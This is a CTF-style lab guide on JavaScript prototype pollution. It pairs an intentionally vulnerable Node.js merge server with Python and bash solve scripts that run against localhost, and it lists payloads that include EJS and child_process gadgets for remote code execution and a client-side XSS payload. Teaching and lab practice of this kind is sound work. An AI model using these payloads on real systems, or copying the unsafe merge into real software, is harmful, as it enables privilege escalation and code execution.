# Prototype Pollution (JavaScript)

> **Category:** Web · Advanced · **Difficulty:** Intermediate → Advanced · **Lab demo:** `solves/s31_proto.py` (verified ✔, plain Node.js 22)
> **Related:** [38 API authorization](../../challenge-types/api-authorization-flaws/README.md) (mass assignment) · [21 SSTI](../../challenge-types/server-side-template-injection/README.md) · [13 DOM XSS](../../challenge-types/dom-based-xss/README.md)
> **Practice first:** exercise W31 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** In JavaScript, almost every object inherits from `Object.prototype`. If attacker input can set a property *on the prototype* (usually via `__proto__` passing through an unsafe recursive merge/clone/set-by-path), **every** object in the process gains that property.
- **Objective:** Make a security check see a property that was never set (`user.isAdmin`), or reach a "gadget" in library code that turns a polluted property into RCE/XSS.
- **Concepts:** Prototype chains, property lookup, `__proto__`/`constructor.prototype`, unsafe merges, gadgets.
- **Why organisers use it:** It's specific to Node/JS, and both the source and the sink must be found.
- **Difficulty:** Intermediate (direct flag check) to Advanced (gadget chains to RCE).

## Recognition
- **Stack:** Node.js/Express (`X-Powered-By: Express`), or client-side JS for the client variant.
- **Code patterns (source given):** hand-written `merge(target, source)`, `deepClone`, `extend`, `defaultsDeep`; lodash `_.merge`/`_.set` (old versions); `obj[key1][key2] = value` with user-controlled keys; `JSON.parse` + merge of the request body into a settings object.
- **Signals:** Endpoints that "update settings/profile" by merging JSON; properties checked that are **never set** on the object (`if (user.isAdmin)` where users are created without `isAdmin`).
- **Different from mass assignment [38](../../challenge-types/api-authorization-flaws/README.md):** mass assignment sets a property on *one* object; pollution sets it on the *prototype*, affecting *all* objects.

## Prerequisites
- **Essential:**
  - Property lookup: if `obj.x` isn't an own property, JS looks at `obj.__proto__.x`, then up the chain to `Object.prototype.x`.
  - `JSON.parse('{"__proto__":{"a":1}}')` creates an **own property named `__proto__`** (not a prototype change). An unsafe merge then does `target["__proto__"]`, which *is* `Object.prototype`, and copies `a` into it.
  - **Own properties shadow inherited ones:** if the object already has `isAdmin: false`, polluting the prototype with `true` doesn't change it.
- **Helpful:** Alternate path `{"constructor":{"prototype":{"x":1}}}` when `__proto__` is filtered; query-string parsers (`qs`) also build nested objects: `?__proto__[x]=1`.
- **Advanced (gadgets):** Polluted options in libraries: EJS `outputFunctionName`/`escapeFunction` → RCE; `child_process.spawn` reading `shell`/`env`/`NODE_OPTIONS` → RCE; Handlebars/Pug compile options; client-side gadgets (jQuery, DOMPurify configs) → XSS.

## Tools
| Tool | Use | Note |
|---|---|---|
| Burp Repeater | Send JSON with `__proto__` | make sure the body stays raw JSON |
| Burp DOM Invader | Client-side pollution sources and gadgets | — |
| `server-side-prototype-pollution` scanner (Burp ext.) | Non-destructive detection (status-code/JSON-spacing gadgets) | — |
| node | Reproduce the merge locally to confirm behaviour | copy the merge function and test |

### Scripts and automation
- **Payload set** (send each to the merge endpoint, then test the sink):
  ```text
  {"__proto__":{"isAdmin":true}}
  {"constructor":{"prototype":{"isAdmin":true}}}
  {"__proto__":{"role":"admin"}}
  {"a":{"__proto__":{"isAdmin":true}}}
  ```
  Query-string form: `?__proto__[isAdmin]=true` or `?constructor[prototype][isAdmin]=true`.
- **Non-destructive server-side detection** (Express): `{"__proto__":{"json spaces":10}}`. If later JSON responses come back indented, you've confirmed pollution without breaking anything.

## Solving workflow
1. **Find merge points:** endpoints that accept nested JSON and store or merge it (settings, profile, preferences, filters).
2. **Find the sink:** a check on a property that's undefined by default (`isAdmin`, `role`, `debug`, `allowed`), or a known gadget library.
3. **Try direct assignment first** (`{"isAdmin": true}`). If it's filtered or ignored, that strongly suggests pollution is the intended route.
4. **Pollute:** `{"__proto__": {"isAdmin": true}}`. If filtered, use `{"constructor": {"prototype": {"isAdmin": true}}}`.
5. **Trigger the sink** (call the admin endpoint) and check for the flag.
6. **If it fails:** the target object may have an *own* property shadowing the prototype (a reset or new account may be needed), or the merge may skip `__proto__`.
7. **Clean up** in shared CTF instances if a reset endpoint exists (pollution affects every player on that process).

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Customise your profile with any JSON. Don't bother setting isAdmin, we filter that."* Target: `http://localhost:5005/api/`. (Source provided.)

**Vulnerable code** (`node/pollution.js`):
<!-- BEGIN lab-source node/pollution.js -->
_Vulnerable code: `challenges/web/scripts/lab/node/pollution.js`_

```javascript
// 31 PROTOTYPE POLLUTION demo on http://127.0.0.1:5005  (plain Node, no dependencies)
// INTENTIONALLY VULNERABLE.
const http = require("http");
const FLAG = process.env.FLAG31 || "FLAG{missing}";

// Typical hand-written deep merge found in CTF source code.
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === "object" && source[key] !== null) {
      if (!target[key]) target[key] = {};
      merge(target[key], source[key]);      // walks into "__proto__": the bug
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

const sessions = { guest: { name: "guest" } };   // note: no isAdmin property at all

function send(res, code, obj) {
  res.writeHead(code, { "Content-Type": "application/json" });
  res.end(JSON.stringify(obj));
}

http.createServer((req, res) => {
  let body = "";
  req.on("data", (c) => (body += c));
  req.on("end", () => {
    if (req.method === "POST" && req.url === "/api/profile") {
      let data;
      try { data = JSON.parse(body); } catch { return send(res, 400, { error: "bad json" }); }
      if (Object.prototype.hasOwnProperty.call(data, "isAdmin"))
        return send(res, 400, { error: "isAdmin cannot be set by users" });
      merge(sessions.guest, data);
      return send(res, 200, { profile: sessions.guest });
    }
    if (req.method === "GET" && req.url === "/api/admin") {
      const user = sessions.guest;
      if (user.isAdmin) return send(res, 200, { flag: FLAG });   // inherited from Object.prototype
      return send(res, 403, { error: "admins only" });
    }
    if (req.method === "POST" && req.url === "/api/reset") {
      delete Object.prototype.isAdmin;
      sessions.guest = { name: "guest" };
      return send(res, 200, { reset: true });
    }
    send(res, 404, { error: "not found" });
  });
}).listen(5005, "127.0.0.1");
```
<!-- END lab-source node/pollution.js -->

**Solve script:**
<!-- BEGIN demo-code s31 -->
_File: `challenges/web/scripts/lab/solves/s31_proto.py`_

```python
"""31 Prototype pollution (Node.js): a recursive merge copies "__proto__" keys into
Object.prototype, so every object suddenly 'has' isAdmin."""
import requests
from common import step, show, find_flag, done

NODE = "http://localhost:5005"
requests.post(f"{NODE}/api/reset")

step("Baseline: admin endpoint refuses")
show("/api/admin", requests.get(f"{NODE}/api/admin").text)
step("Normal profile update merges our JSON into the session object")
show("profile", requests.post(f"{NODE}/api/profile", data='{"name":"player"}').text)
step("Setting isAdmin directly is filtered")
show("isAdmin:true", requests.post(f"{NODE}/api/profile", data='{"isAdmin":true}').text)
step("Pollute the prototype instead. JSON.parse keeps '__proto__' as a normal key")
r = requests.post(f"{NODE}/api/profile", data='{"__proto__":{"isAdmin":true}}')
show("profile", r.text)
r = requests.get(f"{NODE}/api/admin")
show("/api/admin", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s31 -->

**Actual output:**
<!-- BEGIN demo-output s31 -->
```text
$ python3 solves/s31_proto.py
[*] Baseline: admin endpoint refuses
    /api/admin: {"error":"admins only"}
[*] Normal profile update merges our JSON into the session object
    profile: {"profile":{"name":"player"}}
[*] Setting isAdmin directly is filtered
    isAdmin:true: {"error":"isAdmin cannot be set by users"}
[*] Pollute the prototype instead. JSON.parse keeps '__proto__' as a normal key
    profile: {"profile":{"name":"player"}}
    /api/admin: {"flag":"FLAG{proto_poisoned_every_object}"}
[+] FLAG: FLAG{proto_poisoned_every_object}
```
<!-- END demo-output s31 -->

**Interpretation:** `isAdmin` at the top level is rejected. `{"__proto__":{"isAdmin":true}}` passes the filter (the top-level key is `__proto__`), the merge recurses into `target["__proto__"]` = `Object.prototype`, and sets `isAdmin = true` there. The returned profile looks unchanged (the property isn't *own*), but `user.isAdmin` now resolves to `true` through the chain, and `/api/admin` returns the flag.

**Lesson from building this lab:** our first version of the solve set `isAdmin:false` directly before polluting, and **pollution then had no effect**: the own property shadowed the polluted prototype. If pollution "doesn't work", check for an existing own property.

**Why it works:** The merge treats `__proto__` as an ordinary key. Fixes: skip `__proto__`/`constructor`/`prototype` keys, create objects with `Object.create(null)`, use `Map`, or freeze the prototype (`Object.freeze(Object.prototype)`).

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s31 -->
_File: `challenges/web/scripts/lab/solves/s31_proto.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 31 Prototype pollution from a Kali terminal: a direct isAdmin is filtered; {"__proto__":{"isAdmin":true}} is merged.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=http://localhost:5005
curl -s -X POST $N/api/reset >/dev/null
echo "[*] before: $(curl -s $N/api/admin)"
curl -s -X POST $N/api/profile -d '{"isAdmin":true}'; echo "   <- direct property"
curl -s -X POST $N/api/profile -d '{"__proto__":{"isAdmin":true}}'; echo "   <- polluted prototype"
curl -s $N/api/admin | tee /tmp/wk/w31; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w31 | head -1)"
```
<!-- END demo-kali s31 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s31 -->
```text
$ bash solves/s31_proto.sh
[*] before: {"error":"admins only"}
{"error":"isAdmin cannot be set by users"}   <- direct property
{"profile":{"name":"guest"}}   <- polluted prototype
{"flag":"FLAG{proto_poisoned_every_object}"}
[+] FLAG: FLAG{proto_poisoned_every_object}
```
<!-- END demo-kali-output s31 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Shadowing:** an own property on the target object hides the polluted value (see the lesson above).
- **Body not parsed as JSON:** missing `Content-Type: application/json` or a non-JSON parser. The lab parses raw JSON regardless; real apps may not.
- **Expecting the response to show the property:** it won't if it's inherited.
- **Breaking the shared instance:** polluting `toString` or `constructor` can crash the app for everyone. Use harmless property names.
- **Dead end:** the merge filters `__proto__` and `constructor` and the objects are created with null prototypes. Look for mass assignment ([38](../../challenge-types/api-authorization-flaws/README.md)) instead.

### Advanced techniques and variations
- **RCE via EJS gadget:** pollute `{"__proto__":{"outputFunctionName":"x;process.mainModule.require('child_process').execSync('id');x"}}`, then render any EJS template.
- **RCE via child_process:** pollute `shell` and `NODE_OPTIONS` (`--require /proc/self/environ`) before `spawn`/`fork` runs.
- **Client-side → XSS:** pollute a sanitizer's allowed-attributes config or a script-loader's `src` property (`?__proto__[src]=data:,alert(1)`).
- **Lodash `_.set(obj, userPath, value)`:** path `__proto__.isAdmin` (fixed in lodash ≥ 4.17.17; check versions).

## Quick reference
| | |
|---|---|
| **Recognise** | Node/Express; JSON merge/settings endpoints; checks on never-set properties |
| **First 3 actions** | find merge + sink · `{"__proto__":{"isAdmin":true}}` · `{"constructor":{"prototype":{…}}}` |
| **Tools** | Burp, node (local repro), DOM Invader |
| **Key payloads** | `__proto__` · `constructor.prototype` · `?__proto__[x]=1` · json-spaces detection |
| **Next steps** | gadget hunting (EJS/spawn) for RCE |
| **Pitfalls** | own-property shadowing, JSON content type, crashing shared instances |
